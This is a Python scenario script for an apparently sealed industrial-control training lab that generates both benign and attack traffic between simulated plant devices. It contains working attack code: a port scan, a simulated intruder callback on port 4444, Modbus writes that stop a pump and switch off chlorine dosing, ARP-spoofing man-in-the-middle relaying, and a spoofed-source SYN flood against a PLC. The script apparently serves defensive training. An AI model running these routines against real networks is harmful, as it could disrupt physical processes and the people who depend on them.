"""Scenarios of the lab. Each acts only inside the sealed plant network and carries no real malware.

Usage: scenarios.py NAME DEVICE, started as a program of that device.
"""
import socket
import struct
import sys
import threading
import time
import urllib.request

import modbus
from net import DEVICES, card

IP = {name: ip for name, (ip, _) in DEVICES.items()}
# name: (title, what happens, devices that act, is it an attack)
SCENARIOS = {
    "new_laptop": ("A service laptop joins", "A new but harmless computer opens the plant server's web page.", ["laptop"], False),
    "slow_scan": ("Slow scan", "The intruder tries one port of the plant server every 4 seconds.", ["intruder"], True),
    "login_callback": ("Break-in and call back", "The intruder logs in to the plant server, which then connects back to the intruder.", ["intruder", "server"], True),
    "pump_stop": ("Pump stopped by the intruder", "The intruder tells the tank controller to forbid the pump.", ["intruder"], True),
    "hmi_abuse": ("Operator station abused", "The operator station itself sends a command it never used: chlorine dosing off.", ["hmi"], True),
    "man_in_middle": ("Man in the middle", "The intruder redirects the traffic between operator station and tank controller to itself.", ["intruder"], True),
    "flood": ("Connection flood", "Connection requests with false sender addresses hit the tank controller.", ["intruder"], True),
}


def new_laptop():
    for _ in range(6):
        urllib.request.urlopen("http://%s:8080/manual" % IP["server"], timeout=3).read()
        time.sleep(4)


def slow_scan():
    for port in (21, 23, 80, 139, 443, 1433, 3306, 5432, 8000, 8443):
        with socket.socket() as s:
            s.settimeout(1)
            s.connect_ex((IP["server"], port))
        time.sleep(4)


def login_callback(device):
    if device == "server":  # stands for the program that an intruder would leave behind
        time.sleep(12)
        for _ in range(6):
            try:
                with socket.create_connection((IP["intruder"], 4444), timeout=2) as s:
                    s.sendall(b"simulated call back\n")
            except OSError:
                pass
            time.sleep(4)
        return
    listener = socket.create_server(("0.0.0.0", 4444))
    listener.settimeout(15)
    with socket.create_connection((IP["server"], 22), timeout=3) as s:
        s.recv(100)
        end = time.time() + 40
        while time.time() < end:
            try:
                listener.accept()[0].close()
            except OSError:
                break


def pump_stop():
    c = modbus.Client(IP["plc1"])
    c.read(0, 12)
    for _ in range(8):
        c.write(11, 0)
        time.sleep(4)
    c.write(11, 1)  # the lab repairs itself


def hmi_abuse():
    c = modbus.Client(IP["plc2"])
    for _ in range(8):
        c.write_many(11, [0])
        time.sleep(4)
    c.write_many(11, [1])


def _raw():
    s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)
    s.bind(("eth0", 0))
    return s


def _mac(text):
    return bytes.fromhex(text.replace(":", ""))


def _claim(sock, ip, owner, target):
    """An ARP answer to `target` that says: `ip` is at the card of `owner`."""
    mine, theirs = _mac(card(owner)), _mac(card(target))
    sock.send(theirs + mine + b"\x08\x06" + struct.pack(">HHBBH", 1, 0x800, 6, 4, 2) + mine + socket.inet_aton(ip) + theirs + socket.inet_aton(IP[target]))


def man_in_middle():
    """Tells both sides that the other one is at the intruder's card, and passes their packets on unchanged."""
    raw, end = _raw(), time.time() + 40
    listen = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.ntohs(0x0800))
    listen.bind(("eth0", 0))
    listen.settimeout(0.5)
    me = _mac(card("intruder"))
    to = {socket.inet_aton(IP[n]): _mac(card(n)) for n in ("hmi", "plc1")}

    def relay():
        while time.time() < end + 2:
            try:
                f = listen.recv(65535)
            except TimeoutError:
                continue
            if f[:6] == me and f[30:34] in to and f[26:30] in to:
                raw.send(to[f[30:34]] + me + f[12:])

    t = threading.Thread(target=relay)
    t.start()
    while time.time() < end:
        _claim(raw, IP["plc1"], "intruder", "hmi")
        _claim(raw, IP["hmi"], "intruder", "plc1")
        time.sleep(2)
    for _ in range(3):  # put the true addresses back, sent from the intruder's port
        _claim(raw, IP["plc1"], "plc1", "hmi")
        _claim(raw, IP["hmi"], "hmi", "plc1")
        time.sleep(0.2)
    t.join()


def checksum(data):
    total = sum(struct.unpack(">%dH" % (len(data) // 2), data))
    total = (total >> 16) + (total & 0xFFFF)
    return ~(total + (total >> 16)) & 0xFFFF


def flood():
    raw = _raw()
    dst = socket.inet_aton(IP["plc1"])
    for i in range(3000):
        src = bytes([10, 78, i >> 8, i & 255])
        head = struct.pack(">BBHHHBBH4s4s", 0x45, 0, 40, i, 0, 64, 6, 0, src, dst)
        head = head[:10] + struct.pack(">H", checksum(head)) + head[12:]
        tcp = struct.pack(">HHIIBBHHH", 1024 + i, 502, i, 0, 0x50, 2, 1024, 0, 0)
        both = src + dst + struct.pack(">BBH", 0, 6, 20)
        tcp = tcp[:16] + struct.pack(">H", checksum(both + tcp)) + tcp[18:]
        raw.send(_mac(card("plc1")) + _mac(card("intruder")) + b"\x08\x00" + head + tcp)
        time.sleep(0.01)


if __name__ == "__main__":
    name, device = sys.argv[1:3]
    if name not in SCENARIOS:
        sys.exit("unknown scenario")
    globals()[name](*([device] if name == "login_callback" else []))
